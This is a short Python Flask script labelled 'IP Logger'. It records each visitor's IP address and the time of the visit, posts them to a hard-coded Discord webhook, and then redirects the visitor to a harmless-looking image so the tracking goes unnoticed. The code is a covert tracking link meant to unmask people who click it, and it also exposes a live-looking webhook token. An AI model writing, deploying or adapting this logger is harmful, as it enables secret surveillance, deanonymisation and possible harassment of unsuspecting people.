from flask import Flask, request, redirect
from datetime import datetime
import requests


app = Flask(__name__)

def send_ip(ip, date):
    webhook_url = "https://discord.com/api/webhooks/1457724302462947547/1b67FzrC4iDS-R1v_1ge1-TTYasuSdoH2bMnZfXYZGD5pr8iz5HZg9Ody_GSzELPnsJQ"
    data = {
        "content": "",
        "title": "IP Logger"
    }
    data["embeds"] = [
        {
            "title": ip,
            "description": date
         }
    ]
    requests.post(webhook_url, json=data)

@app.route("/")
def index():
    ip = request.environ.get("HTTP_X_FORWARDED_FOR", request.remote_addr)
    date = datetime.today().strftime("%Y-%m-%d %H:%M:%S")

    send_ip(ip, date)

    return redirect("https://i.pinimg.com/736x/42/53/b0/4253b0debb7b11f4c72671cd5b65be2b.jpg")



if __name__ == "__main__":
    app.run(host='0.0.0.0')
